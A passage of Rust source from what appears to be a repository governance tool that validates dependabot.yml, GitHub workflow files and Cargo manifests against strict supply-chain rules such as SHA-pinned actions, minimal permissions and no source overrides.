        let clean = strip_yaml_comment(raw).trim_end();
        let trimmed = clean.trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.contains("auto-merge")
            || lower.contains("auto_merge")
            || lower.contains("automerge")
        {
            errs.push("dependabot.yml must not enable auto-merge".into());
        }
        if matches!(trimmed, "---" | "...")
            || trimmed.starts_with('!')
            || has_yaml_anchor_token(trimmed)
            || has_unquoted_yaml_flow_brackets(trimmed)
        {
            errs.push(format!(
                "dependabot.yml:{line_no}: flow/anchor/multi-doc YAML construct `{trimmed}` is forbidden"
            ));
            return;
        }
        let indent = clean.len() - clean.trim_start_matches(' ').len();
        tokens.push((indent, trimmed.to_string(), line_no));
    }

    let mut version: Option<String> = None;
    let mut saw_updates = false;
    let mut in_updates = false;
    let mut update_dash_indent: Option<usize> = None;
    let mut item_map_indent: Option<usize> = None;
    let mut updates: Vec<DepUpdateEntry> = Vec::new();
    let mut sub_ctx = DepSubCtx::None;

    let apply_update_kv = |upd: &mut DepUpdateEntry,
                           key: &str,
                           val: &str,
                           line_no: usize,
                           ctx: &mut DepSubCtx,
                           map_ind: usize,
                           errs: &mut Vec<String>| {
        *ctx = DepSubCtx::None;
        if !upd.seen_keys.insert(key.to_string()) {
            errs.push(format!(
                "dependabot.yml:{line_no}: duplicate update key `{key}`"
            ));
            return;
        }
        match key {
            "package-ecosystem" => upd.ecosystem = Some(unquote_yaml_scalar(val)),
            "directory" => upd.directory = Some(unquote_yaml_scalar(val)),
            "target-branch" => upd.target_branch = Some(unquote_yaml_scalar(val)),
            "open-pull-requests-limit" => upd.open_pr_limit = Some(unquote_yaml_scalar(val)),
            "schedule" if val.is_empty() => *ctx = DepSubCtx::Schedule(map_ind),
            "commit-message" if val.is_empty() => *ctx = DepSubCtx::CommitMessage(map_ind),
            "groups" if val.is_empty() => {
                *ctx = DepSubCtx::Groups {
                    base_indent: map_ind,
                    group_indent: None,
                    current_group: None,
                    patterns_indent: None,
                    update_types_indent: None,
                };
            }
            "ignore" if val.is_empty() => {
                *ctx = DepSubCtx::Ignore { base_indent: map_ind };
            }
            _ => errs.push(format!(
                "dependabot.yml:{line_no}: unexpected update key `{key}`"
            )),
        }
    };

    for (indent, trimmed, line_no) in tokens {
        if indent == 0 {
            in_updates = false;
            sub_ctx = DepSubCtx::None;
            match split_yaml_kv(&trimmed) {
                Some((k, v)) if k == "version" => {
                    if version.replace(unquote_yaml_scalar(&v)).is_some() {
                        errs.push(format!("dependabot.yml:{line_no}: duplicate `version`"));
                    }
                }
                Some((k, v)) if k == "updates" && v.is_empty() => {
                    if saw_updates {
                        errs.push(format!("dependabot.yml:{line_no}: duplicate `updates`"));
                    }
                    saw_updates = true;
                    in_updates = true;
                }
                _ => errs.push(format!(
                    "dependabot.yml:{line_no}: unexpected top-level entry `{trimmed}`"
                )),
            }
            continue;
        }
        if !in_updates {
            errs.push(format!(
                "dependabot.yml:{line_no}: unexpected indented entry `{trimmed}` outside `updates`"
            ));
            continue;
        }
        if update_dash_indent.is_none() && (trimmed == "-" || trimmed.starts_with("- ")) {
            update_dash_indent = Some(indent);
        }
        if Some(indent) == update_dash_indent && (trimmed == "-" || trimmed.starts_with("- ")) {
            updates.push(DepUpdateEntry::default());
            item_map_indent = None;
            sub_ctx = DepSubCtx::None;
            let rest = trimmed[1..].trim();
            if !rest.is_empty() {
                let derived_map_indent = indent + 2;
                item_map_indent = Some(derived_map_indent);
                if let Some((k, v)) = split_yaml_kv(rest) {
                    let upd = updates.last_mut().unwrap();
                    apply_update_kv(upd, &k, &v, line_no, &mut sub_ctx, derived_map_indent, errs);
                } else {
                    errs.push(format!(
                        "dependabot.yml:{line_no}: malformed update entry `{trimmed}`"
                    ));
                }
            }
            continue;
        }

        let Some(upd) = updates.last_mut() else {
            errs.push(format!(
                "dependabot.yml:{line_no}: entry `{trimmed}` does not belong to an update item"
            ));
            continue;
        };
        let map_ind = *item_map_indent.get_or_insert(indent);
        if indent == map_ind {
            if let Some((k, v)) = split_yaml_kv(&trimmed) {
                apply_update_kv(upd, &k, &v, line_no, &mut sub_ctx, map_ind, errs);
            } else {
                errs.push(format!(
                    "dependabot.yml:{line_no}: expected key-value `{trimmed}`"
                ));
            }
            continue;
        }

        match &mut sub_ctx {
            DepSubCtx::Schedule(base) if indent > *base => match split_yaml_kv(&trimmed) {
                Some((k, v)) if k == "interval" => {
                    if upd
                        .schedule_interval
                        .replace(unquote_yaml_scalar(&v))
                        .is_some()
                    {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `interval`"
                        ));
                    }
                }
                Some((k, v)) if k == "day" => {
                    let val = unquote_yaml_scalar(&v);
                    if !DEPENDABOT_ALLOWED_DAYS.contains(&val.as_str()) {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: `schedule.day` value `{val}` is not allowed (allowlist: monday..sunday lowercase)"
                        ));
                    }
                    if upd.schedule_day.replace(val).is_some() {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `day`"
                        ));
                    }
                }
                Some((k, v)) if k == "time" => {
                    let val = unquote_yaml_scalar(&v);
                    if !is_valid_schedule_time(&val) {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: `schedule.time` value `{val}` must be 24h `HH:MM` in 00:00..23:59"
                        ));
                    }
                    if upd.schedule_time.replace(val).is_some() {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `time`"
                        ));
                    }
                }
                Some((k, v)) if k == "timezone" => {
                    let val = unquote_yaml_scalar(&v);
                    if !DEPENDABOT_ALLOWED_TIMEZONES.contains(&val.as_str()) {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: `schedule.timezone` value `{val}` is not allowed (allowlist: Asia/Seoul)"
                        ));
                    }
                    if upd.schedule_timezone.replace(val).is_some() {
                        errs.push(format!(
                            "dependabot.yml:{line_no}: duplicate schedule key `timezone`"
                        ));
                    }
                }
                _ => errs.push(format!(
                    "dependabot.yml:{line_no}: unexpected schedule entry `{trimmed}`"
                )),
            },
            DepSubCtx::CommitMessage(base) if indent > *base => match split_yaml_kv(&trimmed) {
                Some((k, v)) if k == "prefix" => {
                    upd.commit_prefix = Some(unquote_yaml_scalar(&v));
                }
                _ => errs.push(format!(
                    "dependabot.yml:{line_no}: unexpected commit-message entry `{trimmed}`"
                )),
            },
            DepSubCtx::Groups {
                base_indent,
                group_indent,
                current_group,
                patterns_indent,
                update_types_indent,
            } if indent > *base_indent => {
                let g_ind = *group_indent.get_or_insert(indent);
                if indent == g_ind {
                    match split_yaml_kv(&trimmed) {
                        Some((gname, v)) if v.is_empty() => {
                            if upd.groups.contains_key(&gname) {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: duplicate group `{gname}`"
                                ));
                            }
                            upd.groups.entry(gname.clone()).or_default();
                            upd.group_update_types.entry(gname.clone()).or_default();
                            *current_group = Some(gname);
                            *patterns_indent = None;
                            *update_types_indent = None;
                        }
                        _ => errs.push(format!(
                            "dependabot.yml:{line_no}: malformed group header `{trimmed}`"
                        )),
                    }
                } else if let Some(gname) = current_group.clone() {
                    if let Some(pi) = *patterns_indent {
                        if trimmed.starts_with("- ") && indent >= pi {
                            let pat = unquote_yaml_scalar(trimmed[2..].trim());
                            if !pat.is_empty() {
                                upd.groups.entry(gname).or_default().push(pat);
                            }
                            continue;
                        }
                        if indent > pi {
                            errs.push(format!(
                                "dependabot.yml:{line_no}: unexpected group pattern entry `{trimmed}`"
                            ));
                            continue;
                        }
                        *patterns_indent = None;
                    }
                    if let Some(ui) = *update_types_indent {
                        if trimmed.starts_with("- ") && indent >= ui {
                            let ut = unquote_yaml_scalar(trimmed[2..].trim());
                            upd.group_update_types_item_groups.insert(gname.clone());
                            if !DEPENDABOT_ALLOWED_UPDATE_TYPES.contains(&ut.as_str()) {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: `groups.<name>.update-types` value `{ut}` is not allowed (allowlist: minor, patch; major rejected)"
                                ));
                            } else if upd
                                .group_update_types
                                .get(&gname)
                                .is_some_and(|uts| uts.iter().any(|existing| existing == &ut))
                            {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: `groups.<name>.update-types` value `{ut}` is duplicated (not allowed)"
                                ));
                            } else {
                                upd.group_update_types
                                    .entry(gname)
                                    .or_default()
                                    .push(ut);
                            }
                            continue;
                        }
                        if indent > ui {
                            errs.push(format!(
                                "dependabot.yml:{line_no}: unexpected update-types entry `{trimmed}`"
                            ));
                            continue;
                        }
                        *update_types_indent = None;
                    }
                    match split_yaml_kv(&trimmed) {
                        Some((k, v))
                            if (k == "patterns" || k == "update-types") && v.is_empty() =>
                        {
                            if !upd
                                .seen_group_subkeys
                                .entry(gname.clone())
                                .or_default()
                                .insert(k.to_string())
                            {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: duplicate group key `{k}`"
                                ));
                                continue;
                            }
                            if k == "patterns" {
                                *patterns_indent = Some(indent);
                            } else {
                                upd.group_update_types_declared.insert(gname.clone());
                                *update_types_indent = Some(indent);
                            }
                        }
                        _ => errs.push(format!(
                            "dependabot.yml:{line_no}: unexpected group entry `{trimmed}` (allowlist: patterns, update-types)"
                        )),
                    }
                }
            }
            DepSubCtx::Ignore { base_indent } if indent > *base_indent => {
                if let Some(item) = trimmed.strip_prefix("- ") {
                    upd.ignore_item_lines += 1;
                    match split_yaml_kv(item.trim()) {
                        Some((k, v)) if k == "dependency-name" => {
                            let name = unquote_yaml_scalar(&v);
                            if !DEPENDABOT_ALLOWED_IGNORE_DEPENDENCIES.contains(&name.as_str()) {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: `ignore.dependency-name` value `{name}` is not allowed (allowlist: klaw-*, ksem-*)"
                                ));
                            } else if upd.ignore_dependencies.iter().any(|d| d == &name) {
                                errs.push(format!(
                                    "dependabot.yml:{line_no}: duplicate `ignore.dependency-name` value `{name}`"
                                ));
                            } else {
                                upd.ignore_dependencies.push(name);
                            }
                        }
                        _ => errs.push(format!(
                            "dependabot.yml:{line_no}: `ignore` item must be `- dependency-name: ...` (allowlist: dependency-name): `{trimmed}`"
                        )),
                    }
                } else {
                    errs.push(format!(
                        "dependabot.yml:{line_no}: `ignore` item only allows `- dependency-name: ...` (additional keys forbidden): `{trimmed}`"
                    ));
                }
            }
            _ => errs.push(format!(
                "dependabot.yml:{line_no}: unexpected nested entry `{trimmed}`"
            )),
        }
    }

    if version.as_deref() != Some("2") {
        errs.push(format!(
            "dependabot.yml missing uncommented `version: 2` (got {version:?})"
        ));
    }
    if updates.len() != 2 {
        errs.push(format!(
            "dependabot.yml must define exactly 2 uncommented update entries (got {})",
            updates.len()
        ));
    }

    for upd in &updates {
        for (gname, pats) in &upd.groups {
            if pats.is_empty() {
                errs.push(format!(
                    "dependabot.yml group `{gname}` is missing a non-empty `patterns` list"
                ));
            }
        }
        for gname in &upd.group_update_types_declared {
            if !upd.group_update_types_item_groups.contains(gname) {
                errs.push(format!(
                    "dependabot.yml group `{gname}` has an empty `update-types:` block"
                ));
            }
        }
        if upd.seen_keys.contains("ignore") && upd.ignore_item_lines == 0 {
            errs.push(
                "dependabot.yml `ignore:` block is empty (needs at least one `- dependency-name: ...` item)"
                    .to_string(),
            );
        }
    }

    let check_entry = |eco_name: &str,
                       want_prefix: &str,
                       errs: &mut Vec<String>|
     -> Option<&DepUpdateEntry> {
        let matched: Vec<&DepUpdateEntry> = updates
            .iter()
            .filter(|u| u.ecosystem.as_deref() == Some(eco_name))
            .collect();
        if matched.len() != 1 {
            errs.push(format!(
                "dependabot.yml missing unique uncommented `package-ecosystem: \"{eco_name}\"` (found {})",
                matched.len()
            ));
            return None;
        }
        let u = matched[0];
        if u.directory.as_deref() != Some("/") {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must pin `directory: \"/\"` (got {:?})",
                u.directory
            ));
        }
        if u.target_branch.as_deref() != Some("develop") {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must pin `target-branch: \"develop\"` (got {:?})",
                u.target_branch
            ));
        }
        if u.schedule_interval.as_deref() != Some("weekly") {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must set `schedule.interval: \"weekly\"` (got {:?})",
                u.schedule_interval
            ));
        }
        let limit_ok = u
            .open_pr_limit
            .as_deref()
            .and_then(|s| s.parse::<u32>().ok())
            .is_some_and(|n| (1..=5).contains(&n));
        if !limit_ok {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must set `open-pull-requests-limit` in 1..=5 (got {:?})",
                u.open_pr_limit
            ));
        }
        if u.commit_prefix.as_deref() != Some(want_prefix) {
            errs.push(format!(
                "dependabot.yml `{eco_name}` must set `commit-message.prefix: \"{want_prefix}\"` (got {:?})",
                u.commit_prefix
            ));
        }
        Some(u)
    };

    if let Some(cargo_entry) = check_entry("cargo", "chore(deps)", errs) {
        match cargo_entry.groups.get("rustcrypto-digest") {
            Some(pats) => {
                for req_pat in ["sha2", "md-5"] {
                    if !pats.iter().any(|p| p == req_pat) {
                        errs.push(format!(
                            "dependabot.yml `rustcrypto-digest` group missing uncommented pattern `{req_pat}`"
                        ));
                    }
                }
            }
            None => errs.push(
                "dependabot.yml `cargo` missing uncommented `groups.rustcrypto-digest`".into(),
            ),
        }
    }
    let _ = check_entry("github-actions", "ci(deps)", errs);
}

fn audit_supply_chain(root: &Path) -> Vec<String> {
    let mut errs = Vec::new();

    // 1. Workflows: 40-char lowercase commit SHA pinning & strict top-level `permissions: contents: read`
    let wf_dir = root.join(".github/workflows");
    let mut wf_files: Vec<PathBuf> = match fs::read_dir(&wf_dir) {
        Ok(rd) => rd
            .flatten()
            .map(|e| e.path())
            .filter(|p| {
                p.is_file()
                    && p.extension()
                        .and_then(|x| x.to_str())
                        .is_some_and(|e| e == "yml" || e == "yaml")
            })
            .collect(),
        Err(e) => {
            errs.push(format!("missing workflows dir: {e}"));
            Vec::new()
        }
    };
    wf_files.sort();
    if wf_files.is_empty() {
        errs.push("no workflow files found".into());
    }
    for wf in &wf_files {
        let name = wf.file_name().unwrap().to_string_lossy().to_string();
        let text = fs::read_to_string(wf).unwrap_or_default();
        let mut saw_top_perm = false;
        let mut in_top_perm = false;
        let mut top_contents_read = false;
        let mut in_block_scalar: Option<(usize, bool, Option<usize>)> = None;
        let mut block_continuation: Option<(usize, String)> = None;
        let mut uses_count = 0usize;
        let mut klaw_gov_rev: Option<String> = None;
        let mut saw_klaw_gov_install = false;
        let mut rust_cache_obs: Vec<RustCacheKeyObservation> = Vec::new();
        let mut in_jobs_block = false;
        let mut current_job: Option<String> = None;
        let mut pending_step: Option<PendingStep> = None;

        for (idx, raw) in text.lines().enumerate() {
            let line_no = idx + 1;
            let indent = raw.len() - raw.trim_start_matches(' ').len();
            if let Some((b_indent, folded, ref mut content_indent)) = in_block_scalar {
                if raw.trim().is_empty() || indent > b_indent {
                    // A8: block-scalar 본문을 통째로 건너뛰지 않고 `cargo install` 논리 명령을
                    // 같은 핀·job 검사를 거치게 한다. `run: |` 는 백슬래시 연속 줄을(셸처럼
                    // 백슬래시-개행을 지우고 이어 붙임), `run: >` 는 YAML folded 결합
                    // (연속 줄은 공백 연결, 빈 줄은 개행)을 그대로 재현해 합친다(P1/P2/P3).
                    let t = raw.trim();
                    if folded {
                        if t.is_empty() {
                            if let Some((start_line, mut acc)) = block_continuation.take() {
                                acc.push('\n');
                                block_continuation = Some((start_line, acc));
                            }
                        } else {
                            let base = *content_indent.get_or_insert(indent);
                            match block_continuation.take() {
                                Some((start_line, mut acc)) => {
                                    acc.push(if indent > base { '\n' } else { ' ' });
                                    acc.push_str(t);
                                    block_continuation = Some((start_line, acc));
                                }
                                None => {
                                    block_continuation = Some((line_no, t.to_string()));
                                }
                            }
                        }
                    } else if t.is_empty() {
                        // 빈 줄은 (연속 중이던) 논리 줄을 종료한다.
                        if let Some((start_line, cmd)) = block_continuation.take() {
                            audit_block_scalar_command(
                                &name,
                                start_line,
                                &cmd,
                                current_job.as_deref(),
                                &mut klaw_gov_rev,
                                &mut saw_klaw_gov_install,
                                &mut errs,
                            );
                        }
                    } else if !t.starts_with('#') {
                        let base = *content_indent.get_or_insert(indent);
                        let content = &raw[indent.min(base)..];
                        let has_cont = content.ends_with('\\');
                        let piece = content.strip_suffix('\\').unwrap_or(content);
                        let (start_line, cmd) = match block_continuation.take() {
                            Some((start_line, mut acc)) => {
                                acc.push_str(piece);
                                (start_line, acc)
                            }
                            None => (line_no, piece.to_string()),
                        };
                        if has_cont {
                            block_continuation = Some((start_line, cmd));
                        } else {
                            audit_block_scalar_command(
                                &name,
                                start_line,
                                &cmd,
                                current_job.as_deref(),
                                &mut klaw_gov_rev,
                                &mut saw_klaw_gov_install,
                                &mut errs,
                            );
                        }
                    }
                    continue;
                }
                // block scalar 종료: 아직 검사하지 않은 folded/연속 논리 명령을 flush한다.
                if let Some((start_line, cmd)) = block_continuation.take() {
                    audit_block_scalar_command(
                        &name,
                        start_line,
                        &cmd,
                        current_job.as_deref(),
                        &mut klaw_gov_rev,
                        &mut saw_klaw_gov_install,
                        &mut errs,
                    );
                }
                in_block_scalar = None;
            }
            let clean = strip_yaml_comment(raw).trim_end();
            let trimmed = clean.trim();
            if trimmed.is_empty() {
                continue;
            }
            if in_top_perm {
                if indent == 0 {
                    in_top_perm = false;
                } else {
                    if trimmed == "contents: read" {
                        top_contents_read = true;
                    } else {
                        errs.push(format!(
                            "{name}:{line_no}: non-minimal permission `{trimmed}`"
                        ));
                    }
                    continue;
                }
            }

            let is_step_dash = trimmed == "-" || trimmed.starts_with("- ");
            if pending_step
                .as_ref()
                .is_some_and(|ps| indent <= ps.dash_indent)
            {
                finalize_step(&mut pending_step, &mut rust_cache_obs);
            }
            if is_step_dash {
                pending_step = Some(PendingStep {
                    dash_indent: indent,
                    job: current_job.clone(),
                    ..Default::default()
                });
            }

            let mut cur = trimmed;
            while cur == "-" || cur.starts_with("- ") {
                cur = strip_yaml_node_props(cur[1..].trim());
            }
            cur = strip_yaml_node_props(cur);
            if cur.is_empty() {
                continue;
            }
            if cur.starts_with('*') {
                errs.push(format!(
                    "{name}:{line_no}: YAML alias `{cur}` is not allowed in workflows"
                ));
                continue;
            }

            let mut line_kvs: Vec<(String, String)> = Vec::new();
            let mut starts_block_scalar: Option<bool> = None;
            if cur.starts_with('{') {
                collect_yaml_flow_kvs(cur, &name, line_no, &mut line_kvs, &mut errs);
            } else if let Some((k, v)) = split_yaml_kv(cur) {
                if k == "<<" {
                    errs.push(format!(
                        "{name}:{line_no}: YAML merge key `<<` is not allowed in workflows"
                    ));
                    continue;
                }
                if v.starts_with('*') {
                    errs.push(format!(
                        "{name}:{line_no}: YAML alias `{v}` is not allowed in workflows"
                    ));
                } else if v.starts_with('{') {
                    collect_yaml_flow_kvs(&v, &name, line_no, &mut line_kvs, &mut errs);
                } else if k != "permissions"
                    && k != "uses"
                    && (v.starts_with('|') || v.starts_with('>'))
                {
                    starts_block_scalar = Some(v.starts_with('>'));
                }
                line_kvs.insert(0, (k, v));
            }

            if let Some((fk, _)) = line_kvs.first() {
                if indent == 0 {
                    in_jobs_block = fk == "jobs";
                    current_job = None;
                } else if in_jobs_block && indent == 2 {
                    current_job = Some(fk.clone());
                }
            }

            // `Swatinem/rust-cache` 스텝 컨텍스트와 `with.key` 를 추적한다(ci.yml 캐시 key 게이트 재료).
            let own_kv = line_kvs.first().cloned();
            if let Some(ps) = pending_step.as_mut() {
                if !is_step_dash && ps.in_with && indent <= ps.with_indent {
                    ps.in_with = false;
                }
                if let Some((k, v)) = own_kv.as_ref() {
                    let v_trim = v.trim();
                    if k == "with" && indent <= ps.dash_indent + 2 {
                        if ps.saw_with {
                            ps.malformed = true;
                        }
                        ps.saw_with = true;
                        if v_trim.is_empty() {
                            ps.in_with = true;
                            ps.with_indent = if is_step_dash {
                                ps.dash_indent + 2
                            } else {
                                indent
                            };
                        } else if v_trim.starts_with('{') {
                            if !flow_braces_balanced(v_trim) {
                                ps.malformed = true;
                            } else {
                                for item in split_flow_items(&v_trim[1..v_trim.len() - 1]) {
                                    let Some((fk, fv)) = split_yaml_kv(item) else {
                                        ps.malformed = true;
                                        continue;
                                    };
                                    let fv_trim = fv.trim();
                                    if fk == "key" {
                                        if fv_trim.starts_with('{') || fv_trim.starts_with('[') {
                                            ps.malformed = true;
                                        } else {
                                            ps.key_values.push((line_no, unquote_yaml_scalar(&fv)));
                                        }
                                    } else if fk.eq_ignore_ascii_case("key")
                                        || (fv_trim.starts_with('{')
                                            && flow_contains_key_ci(fv_trim))
                                    {
                                        ps.malformed = true;
                                    }
                                }
                            }
                        } else {
                            ps.malformed = true;
                        }
                    } else if ps.in_with && indent > ps.with_indent {
                        if ps.with_child_indent.is_none() {
                            ps.with_child_indent = Some(indent);
                        }
                        let direct = ps.with_child_indent == Some(indent);
                        if k == "key" {
                            if !direct || v_trim.starts_with('{') || v_trim.starts_with('[') {
                                ps.malformed = true;
                            } else {
                                ps.key_values.push((line_no, unquote_yaml_scalar(v)));
                            }
                        } else if k.eq_ignore_ascii_case("key")
                            || (v_trim.starts_with('{') && flow_contains_key_ci(v_trim))
                        {
                            ps.malformed = true;
                        }
                    } else if k.eq_ignore_ascii_case("key") {
                        ps.malformed = true;
                    }
                }
            }

            for (k, v) in line_kvs {
                if k == "permissions" {
                    if indent == 0 && trimmed == "permissions:" && !saw_top_perm {
                        saw_top_perm = true;
                        in_top_perm = true;
                    } else if indent == 0 {
                        errs.push(format!(
                            "{name}:{line_no}: top-level permissions must be block style `permissions: contents: read` (got `{trimmed}`)"
                        ));
                    } else {
                        errs.push(format!(
                            "{name}:{line_no}: job-level permissions override `{trimmed}` is not allowed (top-level `permissions: contents: read` only)"
                        ));
                    }
                } else if k == "uses" {
                    uses_count += 1;
                    let target = unquote_yaml_scalar(&v);
                    match target.rsplit_once('@') {
                        Some((act, sha)) if act.contains('/') && is_lower_hex_40(sha) => {}
                        _ => errs.push(format!(
                            "{name}:{line_no}: unpinned action `{target}` (expected 40-char lowercase SHA)"
                        )),
                    }
                    if act_is_rust_cache(&target) {
                        if let Some(ps) = pending_step.as_mut() {
                            if ps.rust_cache_uses_line.is_some()
                                && ps.rust_cache_uses_line != Some(line_no)
                            {
                                errs.push(format!(
                                    "{name}:{line_no}: duplicate `uses:` on `Swatinem/rust-cache` step is forbidden"
                                ));
                            } else if ps.rust_cache_uses_line.is_none() {
                                ps.rust_cache_uses_line = Some(line_no);
                            }
                        } else {
                            errs.push(format!(
                                "{name}:{line_no}: `Swatinem/rust-cache` step must be a `-` list entry"
                            ));
                        }
                    }
                } else if k == "run" {
                    let cmd = unquote_yaml_scalar(&v);
                    if cmd.contains("cargo") && cmd.contains("install") && cmd.contains("klaw-gov")
                    {
                        audit_klaw_gov_install(
                            &name,
                            line_no,
                            &cmd,
                            current_job.as_deref(),
                            &mut klaw_gov_rev,
                            &mut saw_klaw_gov_install,
                            &mut errs,
                        );
                    }
                }
            }

            if let Some(folded) = starts_block_scalar {
                in_block_scalar = Some((indent, folded, None));
                block_continuation = None;
            }
        }
        if let Some((start_line, cmd)) = block_continuation.take() {
            audit_block_scalar_command(
                &name,
                start_line,
                &cmd,
                current_job.as_deref(),
                &mut klaw_gov_rev,
                &mut saw_klaw_gov_install,
                &mut errs,
            );
        }
        finalize_step(&mut pending_step, &mut rust_cache_obs);
        if name == "ci.yml" {
            if !saw_klaw_gov_install {
                errs.push(
                    "ci.yml: governance job must install `klaw-gov` with `--locked --git https://github.com/klaw-lean4/klaw-spec --rev <40-hex>`"
                        .into(),
                );
            }
            if let Some(rev) = klaw_gov_rev.as_deref() {
                let expected_key = format!("klaw-gov-{}", &rev[..12]);
                let mut saw_governance_cache_step = false;
                for obs in &rust_cache_obs {
                    let job = obs.job.as_deref().unwrap_or("<unknown>");
                    let is_governance = obs.job.as_deref() == Some("governance");
                    if is_governance {
                        saw_governance_cache_step = true;
                    }
                    if obs.malformed {
                        errs.push(format!(
                            "ci.yml:{}: `Swatinem/rust-cache` step in job `{job}` has malformed `with.key` mapping (expected `with.key: {expected_key}`)",
                            obs.uses_line
                        ));
                        continue;
                    }
                    if is_governance {
                        match obs.keys.as_slice() {
                            [(_, key)] if key == &expected_key => {}
                            [(line, key)] => errs.push(format!(
                                "ci.yml:{line}: governance job `Swatinem/rust-cache` `with.key` must equal the `klaw-gov` `--rev` 12-char prefix (`{expected_key}`), got `{key}`"
                            )),
                            [] => errs.push(format!(
                                "ci.yml:{}: governance job `Swatinem/rust-cache` step must set `with.key: {expected_key}`",
                                obs.uses_line
                            )),
                            many => errs.push(format!(
                                "ci.yml:{}: duplicate `with.key` on governance job `Swatinem/rust-cache` step is forbidden ({} values)",
                                obs.uses_line,
                                many.len()
                            )),
                        }
                    }
                }
                if !saw_governance_cache_step {
                    errs.push(format!(
                        "ci.yml: governance job must include a `Swatinem/rust-cache` step with `with.key: {expected_key}`"
                    ));
                }
            }
        }
        if !saw_top_perm || !top_contents_read {
            errs.push(format!(
                "{name}: missing top-level `permissions: contents: read`"
            ));
        }
        if uses_count == 0 {
            errs.push(format!("{name}: zero `uses:` steps"));
        }
    }

    // 2. Dependabot (주석 제거 후 구조·생태계·그룹·디렉터리·한도 전수 검증)
    let dep_path = root.join(".github/dependabot.yml");
    match fs::read_to_string(&dep_path) {
        Ok(dep) => audit_dependabot(&dep, &mut errs),
        Err(_) => errs.push("missing .github/dependabot.yml".into()),
    }

    // 3. Root Cargo.toml (정규화된 TOML 표·점 키 기준으로 검증)
    let root_toml = fs::read_to_string(root.join("Cargo.toml")).unwrap_or_default();
    let root_doc = parse_toml_doc(&root_toml);
    for pe in &root_doc.parse_errors {
        errs.push(format!("root Cargo.toml TOML parse error: {pe}"));
    }
    // 루트 매니페스트의 `[patch]`/`[replace]` 소스 오버라이드 표·키(인용·이스케이프 세그먼트 포함) 차단
    let mut root_override_headers: Vec<Vec<String>> = Vec::new();
    for hdr in &root_doc.headers {
        if hdr
            .path
            .first()
            .is_some_and(|seg| FORBIDDEN_OVERRIDE_TABLES.contains(&seg.as_str()))
        {
            errs.push(format!(
                "root Cargo.toml disallowed source override table `[{}]` (normalized `{}` at line {})",
                hdr.raw_name,
                hdr.path.join("."),
                hdr.line
            ));
            root_override_headers.push(hdr.path.clone());
        }
    }
    for entry in &root_doc.entries {
        if root_override_headers
            .iter()
            .any(|bad| entry.full_path.starts_with(bad))
        {
            continue;
        }
        if entry
            .full_path
            .first()
            .is_some_and(|seg| FORBIDDEN_OVERRIDE_TABLES.contains(&seg.as_str()))
        {
            errs.push(format!(
                "root Cargo.toml disallowed source override key `{}` (`{} = {}` at line {})",
                entry.full_path.join("."),
                entry.raw_key,
                entry.value,
                entry.line
            ));
        }
    }
    if !doc_has_header(&root_doc, &["workspace", "dependencies"]) {
        errs.push("root Cargo.toml missing `[workspace.dependencies]`".into());
    }
    if !doc_has_header(&root_doc, &["profile", "release"]) {
        errs.push("root Cargo.toml missing `[profile.release]`".into());
    }
    for key in ["overflow-checks", "debug-assertions"] {
        let vals = doc_values(&root_doc, &["profile", "release", key]);
        match vals.as_slice() {
            ["true"] => {}
            [] => errs.push(format!("root Cargo.toml missing `{key} = true`")),
            other => errs.push(format!(
                "root Cargo.toml weakens or duplicates `{key}` ({other:?}, expected single boolean `true`)"
            )),
        }
    }

    // 4. Member crates: no dead Cargo.lock, workspace=true deps, publish=false, rust-version="1.100", autobins=false, explicit targets
    let expected_members: BTreeSet<&str> = [
        "klaw-bench",
        "klaw-db",
        "klaw-db-load",
        "klaw-query",
        "klaw-serve",
        "klaw-store",
    ]
    .into_iter()
    .collect();
    let mut seen_members = BTreeSet::new();
    if let Ok(rd) = fs::read_dir(root.join("crates")) {
        for ent in rd.flatten() {
            let dir = ent.path();
            if !dir.is_dir() {
                continue;
            }
            let cname = dir.file_name().unwrap().to_string_lossy().to_string();
            seen_members.insert(cname.clone());
            if dir.join("Cargo.lock").exists() {
                errs.push(format!("dead member lockfile: crates/{cname}/Cargo.lock"));
            }
            let mtext = fs::read_to_string(dir.join("Cargo.toml")).unwrap_or_default();
            let doc = parse_toml_doc(&mtext);
            for pe in &doc.parse_errors {
                errs.push(format!("crates/{cname}/Cargo.toml TOML parse error: {pe}"));
            }

            // 멤버 매니페스트의 `[patch]`/`[replace]` 소스 오버라이드 표·키(인용·이스케이프 세그먼트 포함) 차단
            let mut override_headers: Vec<Vec<String>> = Vec::new();
            for hdr in &doc.headers {
                if hdr
                    .path
                    .first()
                    .is_some_and(|seg| FORBIDDEN_OVERRIDE_TABLES.contains(&seg.as_str()))
                {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml disallowed source override table `[{}]` (normalized `{}` at line {})",
                        hdr.raw_name,
                        hdr.path.join("."),
                        hdr.line
                    ));
                    override_headers.push(hdr.path.clone());
                }
            }
            for entry in &doc.entries {
                if override_headers
                    .iter()
                    .any(|bad| entry.full_path.starts_with(bad))
                {
                    continue;
                }
                if entry
                    .full_path
                    .first()
                    .is_some_and(|seg| FORBIDDEN_OVERRIDE_TABLES.contains(&seg.as_str()))
                {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml disallowed source override key `{}` (`{} = {}` at line {})",
                        entry.full_path.join("."),
                        entry.raw_key,
                        entry.value,
                        entry.line
                    ));
                }
            }

            for (key, display) in [
                ("publish", "publish = false"),
                ("autobins", "autobins = false"),
            ] {
                if doc_values(&doc, &["package", key]).as_slice() != ["false"] {
                    errs.push(format!(
                        "crates/{cname}/Cargo.toml missing `{display}` in [package]"
                    ));
                }
            }
            let rv_ok = match doc_values(&doc, &["package", "rust-version"]).as_slice() {
                [raw] => unquote_toml_string(raw).as_deref() == Some("1.100"),
                _ => false,
            };
            if !rv_ok {
